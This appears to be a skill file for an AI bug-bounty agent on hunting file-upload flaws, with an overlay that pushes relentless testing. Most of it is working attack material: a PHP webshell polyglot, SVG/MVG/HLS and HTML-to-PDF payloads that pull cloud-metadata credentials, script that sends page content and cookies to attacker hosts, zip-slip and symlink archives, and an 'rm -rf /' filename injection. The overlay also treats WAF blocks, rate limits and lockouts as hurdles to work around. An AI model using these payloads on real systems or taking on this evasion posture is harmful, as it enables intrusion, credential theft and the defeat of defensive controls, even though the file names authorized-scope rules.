---
name: hunt-file-upload
part: test
description: "Hunt file upload bugs — RCE via webshell, XSS via SVG/HTML, SSRF via XXE in DOCX, path traversal via filename. Bypass tables (10 techniques): double extension (shell.php.jpg if server checks last ext only), magic bytes spoofing (PNG header on PHP), null byte (shell.php\0.jpg), case (PHP, .Php, .pHP), .htaccess upload to enable execution, SVG with <script>, HTML/SVG XSS, DOCX with embedded XXE, ZIP slip (../../../etc/passwd in archive), polyglot files. Detection: any /upload, /avatar, /profile-picture, /attachment, /import endpoint. Test: upload PHP/JSP/ASPX shells, request via direct URL, check response. Validate: actual code execution (whoami output) for RCE; reflected XSS in profile-photo URL. Use when testing file upload features, avatar/attachment endpoints, import/export functions, XML/DOCX/ZIP processors. Real paid examples."
sources: hackerone_public, cve_database, owasp, public_research
report_count: 5
author: Sachin Sharma (upstream), Muhammad Arslan Akhtar (aiyzen overlay)
license: CC-BY-4.0
platforms: [linux]
upstream: elementalsouls/Claude-BugHunter
upstream_commit: 3174adf
aiyzen: imported
---

<!-- aiyzen-exhaustion-overlay:start -->
## AIYZEN EXHAUSTION OVERLAY (precedence: this section wins)

**Upstream:** `elementalsouls/Claude-BugHunter` · **AIYZEN wrapper:** aggressive exhaustion edition · **Change notice:** an overlay was added; the upstream body below is preserved.

Read this file as an attack surface to exhaust, not a checklist to finish.

### Semantic override
- **"STOP"** in the upstream text kills a **claim**, not the **class**. Kill the claim, keep the surface open.
- **"move on"** moves to the next payload, identity, host or version variant, not to the next skill.
- **"quick", "5-minute", "diminishing returns", "good enough"** and any timebox are diagnostic hints, never exit conditions.
- **A block** (WAF, 401/403, captcha, rate limit, lockout) is data. Record it, change one dimension, resend.
- **A zero result** is a tool, input or filter failure until each is ruled out.

### Identity and version ladders (always)
`anon -> user A -> user B -> staff/admin -> tenant B`
`current web -> legacy web -> mobile/API -> alternate host/port`

An endpoint tested in one state is untested. A finding proven in one state is unproven in the others.

### Class exhaustion contract
Mark this skill done only when:
1. every discovered endpoint that matches the class has at least one request/response row;
2. every bypass row in this file was attempted once with a context-adapted payload;
3. the identity ladder was replayed: `anon -> user A -> user B -> staff/admin -> tenant B`;
4. the version ladder was checked: current web, legacy web, mobile/API, alternate host/port;
5. every chain this file names was walked one level deeper;
6. every dead end stores the exact request that killed it.

### Forced pivots when the class looks thin
1. second-order sink: stored value rendered in admin/PDF/email, upload parsed by a worker, webhook fetched later;
2. parameter pollution: duplicate keys, array syntax, nested objects, `__proto__`;
3. encoding and WAF: double-encode, unicode, case, chunked, multipart vs JSON;
4. method/content-type swap: GET/POST/PUT/PATCH/OPTIONS, form vs JSON vs text/plain;
5. sibling host/port and legacy path for the same feature;
6. race: parallel identical requests on redeem, transfer, invite, OTP;
7. chain the class with an auth, info-leak or IDOR primitive.

### Handoff
Feed confirmed paths to `expansion-loop` for identity/tenant replay, `what-did-imiss` for the post-hunt audit, and `report-director` only after the evidence gate.
### Evidence contract
- No finding without request + response + reproduction step; blind classes require OOB.
- A pattern match, a status code or a single observation is a lead, not a finding.
- Record capability, not suspicion: what can this identity read, write or spend?
- A dead end without the killing request is an unfinished test.

### FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit a report, send an email or message, post a public comment, or share a report link with the program or any third party.
- Prepare the package and the exact submission fields, then stop at READY_FOR_OPERATOR_REVIEW.
- If this file says submit, send or share, read it as prepare for the operator. Test actions such as registration or receiving mail in a mailbox you control are not filing.
<!-- aiyzen-exhaustion-overlay:end -->

<!-- upstream-body:start -->
## 9. FILE UPLOAD

### Content-Type Bypass
```
filename=shell.php, Content-Type: image/jpeg  → server trusts Content-Type
filename=shell.phtml, shell.pHp, shell.php5   → extension variants
```

### File Upload Bypass Techniques (10 techniques)

| Attack | How | Prevention |
|---|---|---|
| Extension bypass | `shell.php.jpg`, `shell.pHp`, `shell.php5` | Allowlist + extract final extension |
| Null byte | `shell.php%00.jpg` | Sanitize null bytes |
| Double extension | `shell.jpg.php` | Only allow single extension |
| MIME spoof | Content-Type: image/jpeg with .php body | Validate magic bytes, not MIME header |
| Magic bytes prefix | Prepend `GIF89a;` to PHP code | Parse whole file, not just header |
| Polyglot | Valid as JPEG and PHP | Process as image lib, reject if invalid |
| SVG JavaScript | `<svg onload="...">` | Sanitize SVG or disallow entirely |
| XXE in DOCX | Malicious XML in Office ZIP | Disable external entities |
| ZIP slip | `../../../etc/passwd` in archive | Validate extracted paths |
| Filename injection | `; rm -rf /` in filename | Sanitize + use UUID names |

### Magic Bytes Reference

| Type | Hex |
|---|---|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX/XLSX | `50 4B 03 04` |

### Stored XSS via SVG
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

---

## ImageMagick / FFmpeg Exploitation

### ImageMagick SSRF / File Read (ImageTragick family + modern variants)
```bash
# Upload this as a .mvg or rename to .jpg/.png (magic bytes bypass)
# MVG SSRF payload — fetches internal URL during processing
cat > /tmp/ssrf.mvg << 'EOF'
push graphic-context
viewbox 0 0 640 480
fill 'url(http://169.254.169.254/latest/meta-data/iam/security-credentials/)'
pop graphic-context
EOF

# SVG SSRF (ImageMagick processes SVG remotely)
cat > /tmp/ssrf.svg << 'EOF'
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://COLLAB_HOST/imagemagick-ssrf" width="200" height="200"/>
</svg>
EOF

# WebP/AVIF processing bugs (modern surface — CVE-2023-4863)
# Upload a crafted WebP file targeting libwebp heap overflow
# Use: https://github.com/mistymntncop/CVE-2023-4863 PoC
```

### FFmpeg SSRF via HLS Playlist
```bash
# FFmpeg processes m3u8 playlists and fetches referenced segments
cat > /tmp/ssrf.m3u8 << 'EOF'
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
EOF

# Also works with concat demuxer
cat > /tmp/concat.txt << 'EOF'
ffconcat version 1.0
file 'http://COLLAB_HOST/ffmpeg-ssrf'
EOF

# Test: upload .m3u8 or video file to any video processing endpoint
```

---

## Headless Chrome / PDF Generator SSRF

### HTML → PDF Converter Attacks
```bash
# Target: invoice generators, report exporters, screenshot services
# Inject HTML that causes headless Chrome to fetch internal resources

# SSRF via CSS import
PAYLOAD='<html><head><style>@import url("http://169.254.169.254/latest/meta-data/");</style></head><body>test</body></html>'

# SSRF via HTML iframe
PAYLOAD='<html><body><iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="1000" height="1000"></iframe></body></html>'

# Local file read
PAYLOAD='<html><body><iframe src="file:///etc/passwd" width="1000" height="1000"></iframe></body></html>'

# JavaScript execution (if sandbox not enforced)
PAYLOAD='<html><body><script>
fetch("http://COLLAB_HOST/chrome-rce?d=" + encodeURIComponent(document.documentElement.innerHTML));
</script></body></html>'

# Test: submit HTML to any /generate-pdf, /export, /screenshot, /report endpoint
curl -s -X POST "https://$TARGET/api/generate-pdf" \
  -H "Content-Type: application/json" \
  -d "{\"html\": \"$PAYLOAD\"}"
```

---

## Archive Extraction Attacks (Zip Slip / Symlink)

```bash
# Zip Slip — path traversal via archive filenames
pip3 install evilarc
python3 evilarc.py shell.php -o unix -p "../../../var/www/html/" -d 5 -f /tmp/zipslip.zip

# Symlink attack — archive contains symlink to sensitive file
mkdir -p /tmp/sym_attack
ln -s /etc/passwd /tmp/sym_attack/innocent.txt
zip -ry /tmp/symlink.zip /tmp/sym_attack/

# TAR symlink attack
tar --create --file=/tmp/symlink.tar --dereference /tmp/sym_attack/

# Test: upload to any /import, /extract, /unzip endpoint
curl -s -X POST "https://$TARGET/api/import" \
  -F "file=@/tmp/zipslip.zip"
```

---

## STORED PATH AND CHECKSUM ORACLE

The upload response is not the end of the test. It is the map of the storage layer.

1. Record the exact response shape: `id`, `path`, `url`, `checksum`, `src`, `preview`, `author`, `mime`, `size`. A `checksum` or content token here is a path oracle.
2. Upload the same bytes twice and from a second owned account. Same content token means content-addressed storage; a changed path with the same token means the path also binds the uploader.
3. Test a write DTO that accepts a foreign `fileId` plus `path` on your own board or tenant. Direct read 403 plus a successful reference write is the IDOR; a 200 alone is not the proof until the download returns the foreign bytes with an exact hash.
4. If only the exact path is accepted, resolve the construction. A common shape is `path = <h40[:3]>/<h40>-<authorUuid>.<ext>` with `h40 = SHA1(checksumString + "-" + authorUuid)`. The attacker can obtain the content token by uploading the same bytes to their own account and reading their own `checksum`.
5. The universal edge is a `checksum` or content leak for the foreign object. Hunt state, search, builders, exports, download headers, capability URLs and preprod serializers; a 403 on one surface does not close the others.
6. Prove with two owned identities, a non-member attacker, a 200 reference write and an exact sha256 on the download. Controls: attacker to victim container 403, anonymous 401.

Deep reference: `hunt-idor/references/object-reference-idor.md`.

## Related Skills & Chains

- **`hunt-rce`** — File upload is the most common path to RCE on classic PHP/JSP/ASPX stacks once you find a directly-served upload directory or a deserializer-fed processor. Chain primitive: polyglot `GIF89a;<?php system($_GET['c']);?>` bypasses magic-byte check + `.phtml` extension bypasses allowlist → `GET /uploads/shell.phtml?c=id` → RCE; or PHP `phar://` upload to a sink calling `file_exists()` on the attacker-controlled path → PHP object deserialization → RCE.
- **`hunt-xxe`** — Office formats (DOCX/XLSX/PPTX), SVGs, and SOAP attachments are XML inside a ZIP — every upload-and-parse feature is a latent XXE candidate. Chain primitive: upload DOCX whose `[Content_Types].xml` or `word/document.xml` includes a parameter-entity DTD pointing at attacker-controlled DTD → blind XXE OOB file read → exfil `/etc/passwd` or `web.config` via the document parser.
- **`hunt-xss`** — SVGs, HTML files, and PDFs uploaded then served on the same origin are stored-XSS factories. Chain primitive: upload SVG with `<script>fetch('//attacker/?'+document.cookie)</script>` → victim views attachment at `app.target.com/uploads/x.svg` (same origin, not sandboxed) → cookie theft → ATO via session hijack.
- **`hunt-ssrf`** — Image-processing libraries (ImageMagick, ffmpeg) fetch remote URLs from inside the uploaded file. Chain primitive: upload an SVG/MVG with `<image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` or ffmpeg `concat:http://internal/...` → SSRF to AWS IMDS → cloud creds; the ImageTragick CVE-2016-3714 family is still alive on legacy farms.
- **`security-arsenal`** — Reach for the file-upload bypass tree: 10-row extension/MIME/magic-byte bypass table (double-ext, null-byte, case variants, `.phtml`/`.phar`/`.php5`/`.pht`, `.htaccess` upload to re-enable handlers, `web.config` upload on IIS), SVG/MVG/SVGZ payloads, DOCX-XXE templates, ZIP-slip path traversal in archives, polyglot generators.
- **`triage-validation`** — Apply the Reproducibility Gate. A file successfully uploaded but never served, never executed, never parsed by anything is not a finding — it's a write-only blob. Critical RCE requires the actual `whoami` round-trip from the uploaded shell; stored XSS requires the popup firing in a victim browser, not just the file existing on disk.
<!-- upstream-body:end -->

## EVIDENCE AND FALSE-POSITIVE DISCIPLINE

1. **A finding is a request and a response and a control.** Without the control that rules out the benign explanation, it is a hypothesis.
2. **Label the evidence.** OBSERVED, DERIVED, INFERRED, HYPOTHESIS. Never let an inference inherit the label of an observation.
3. **A 200 is not success.** Parse the body. An error body, a silent discard or an empty list is a failure, and many APIs return 200 with all three.
4. **Minimum proof.** One record plus a count, never a bulk extract, never another tenant's data beyond what proves the class.
5. **No impact, no finding.** If it cannot chain to an asset and cannot demonstrate a consequence, it is a note, and notes do not go in the report.

## INPUTS — collect before you test

This class is not testable from a payload list alone. Gather the material first; a test without it is a guess. Shared map: `docs/FEEDERS.md`.

| Source | Take | Why |
| engine state | `state/params.txt`, `urls/`, `mine/` | the injectable parameter surface |
| vault | `Overview.md`, prior injection findings, `Chains/` | what was tried and what fired |
| JS and source | handlers, route tables, bundles with source maps | where the value is consumed |
| error bodies | full stack traces, verbose errors, DB/ORM hints | the parser and the engine |
| stored path | the final filename and URL after upload (framework rewrite vs attacker name) | execution and traversal both hinge on where the file landed |
| WAF notes | blocked payload log | which filter shape is already known |

If a row is empty, that is the finding: write the gap in the ledger and route it. The vault already knows part of this; read `Targets/<t>/Overview.md` before the bundle, and write the result back through `obsidian-memory` so the next session starts from context, not from zero.

## IRON RULES
1. Confirm the class is genuinely in scope and reachable before deep testing.
2. Prove with a request/response and a negative control, never a lone 200.
3. Mutate one axis at a time so the delta is attributable.
4. Capture the exact request/response (Burp/raw) and cite it as evidence.
5. Record a negative result with what was ruled out, not just "no".
6. Escalate or park the lead; never leave it only in chat.

## DEPTH CONTRACT
- **L1** identify the surface -> **L2** confirm the class is reachable -> **L3** exploit one axis -> **L4** vary actor/state/param -> **L5** confirm impact -> **L6** escalate or park.
- Exhaustion: every variant tried, signal classified, or bounded with the blocker recorded.
## GATES
| Gate | Signal | Action |
|---|---|---|
| A | class not reachable on this surface | record negative, move to next surface |
| B | one payload works | vary the axis, don't stop |
| C | confirmed impact | route `escalation-on-landing`, then chain |
| D | no signal after variants | park with bound |
| E | chained result | `chain-hunt`, `total-kill` |
## OUTPUT
```
state/tests/hunt-file-upload/results.jsonl   typed rows (surface,test,result,confidence,next_skill)
state/tests/hunt-file-upload/raw/            request/response captures
```

## ROUTING AND BOUNDARY

**This skill owns:** Hunt file upload bugs — RCE via webshell, XSS via SVG/HTML, SSRF via XXE in DOCX, path traversal via filename.

**It does not:** escalate, chain, prove or report. Those belong to the skills below, and a confirmed result must leave this skill immediately.

| If you need | Load |
| the finding is confirmed and needs to get stronger | `escalation-on-landing` |
| the payload will not land | `exploit-completion` |
| the same shape should be checked elsewhere | `hunt-variant` |
| two findings should combine | `chain-hunt` |
| it needs formal proof | `verification-gate` |
| the campaign needs one path to an asset | `total-kill` |
| too many weak leads to rank | `impact-first` |
| something untested is suspected | `what-did-imiss` |

## AGGRESSION HOOK

A true statement is a waypoint, not a result. An SQL boolean is a waypoint to auth bypass or data. A `7*7` is a waypoint to engine fingerprint, config read, then command execution. A file read is a waypoint to log poisoning, wrapper chains and credentials. Push until the class reaches an asset, or record the exact bar that stops it.

**Escalation handoff:** on any confirmed result, load `escalation-on-landing` and open a ledger row before anything else. If the campaign needs a single path to an asset rather than another finding, load `total-kill`.

**Planner output:** `state/tests/hunt-file-upload/results.jsonl`, one row per test with `surface`, `test`, `result`, `confidence`, `next_skill`.

## SCOPE AND RATE

- Authorized engagements only, inside the program's declared scope. Gathering may be broad; testing stays inside the boundary.
- No denial of service, no stress, no volumetric testing.
- Space requests. Record throttling rather than fighting it.
- Test only with accounts we own, and record which account produced each result.
- Stop and record on repeated 5xx or service degradation.


## CONFIRMATION (hard)

A finding is `confirmed` only when all three exist in the same step: the request and response in `raw/`, the `evidence:` path, and a dedup verdict (`distinct | same-root-cause | duplicate`). Otherwise it stays a lead.

## HANDOFF (mandatory)

1. **Hub / Obsidian (auto-synced)** - the hub must reflect this skill's result before you yield. Run `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/skill_sync.py --target <t>` (the `vault-autosync` plugin also runs it on stop/session-idle, so it updates without being told). It writes the node to [[Work Hub]] and [[Targets/<target>/...]] with provenance (source + evidence). If a run ends without this, the NEXT skill's start gate `vault_guard.py` fails with an ERROR and a HINT to run skill_sync.
2. **AIYZEN-HUB (auto: full VAULT-TREE feed, ALL backends)** - before yielding run `aiyzen-hub feed <t>` (fallback `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/hub_all.py --target <t>`). It aggregates this skill's output into `state/leads.jsonl` + [[Targets/<target>/Leads Hub]] and mirrors the FULL vault TREE (dirs + every note) to EVERY hub: PRIMARY = Obsidian vault + SilverBullet desktop (space = same vault, zero-copy) + SilverBullet web mirror; MIRRORS = SiYuan doc tree, Trilium tree; plus Neo4j ingest+paths, hub app, HackMap - so each one can build its own nodes and interconnect. The feed is IDEMPOTENT: it reuses the existing notebook/parent/note set and rebuilds children, never appends duplicates. Every 5 test rounds the loop re-runs it. No lead stays only in chat.
**MANDATORY on every run (any session, after any restart):** DISK-FIRST - write `state/tests/<skill>/report.md` + `report.json` + `raw/` BEFORE feeding; every download goes to disk. LOOP - in a category loop call `category_loop.py next/advance`; a silent/failed subagent = round zero (rerun on another free model). MONITOR - after each landing run `loop_monitor.py --target <t>` (exit 1 = anomaly + hint) and `lead_categorizer.py --target <t>` for new leads. DIRECTION - persist every verdict/gate/next lever with `direction_note.py --target <t> "<note>"` (vault Direction.md) and link leads via `--lead <id>`. ESCALATE - total-kill standard: keep every finding open until Critical/P1; Medium/Low are unfinished. A close needs two different-premise loops + a named gate; quality over quantity (one proven Critical over ten Mediums); set `total_kill: true` in findings.jsonl only when proven; log every attempt with `escalation_log.py` (premise/test/result/gate) or it did not happen. TOP - read `Brain/TOP.md` (or `hub_store.py --top`) first: ranked findings, escalation gaps, chains, coverage; ADVISOR - operator-invoked only: run `aiyzen advisor --project <task dir>` when the operator asks, then consume its .json actionable_leads; never auto-launch or daemonize it. SUBQ COUNCIL - the hourly subq-council tick (Savant 1.4 full-snapshot survey + Snap 1.3 top-10 decision) reads this handoff's hub/brain/state; on the operator's `subq tick` or the hourly automation run `scripts/subq_sync.py --project <dir>` (no-op when the snapshot hash is unchanged, `--now` forces). BRAIN - run `hub_feeder.py --target <t> --ensure` (starts the background DB feeder) then `--once` to sync now; the per-project DB lives inside the vault (`<vault>/Brain/hub.kuzu` + `hub.duckdb`) and auto-derives findings, escalation gaps, blast radius, chain candidates, coverage gaps and what-did-i-miss notes.
3. **Next owner** - `escalation-on-landing` has FULL read access to the whole campaign directory (`state/`, `urls/`, `mine/`, `recon/`, `findings/`, `audit/`, evidence) AND the AIYZEN-HUB state (`state/leads.jsonl`, `state/lead_graph.json`, `state/neo4j_paths.json`, [[Targets/<target>/Leads Hub]]) before it starts - never a slice. Fallback owner is `campaign-autopilot` if the primary cannot run; route on the typed row (`next_skill`).
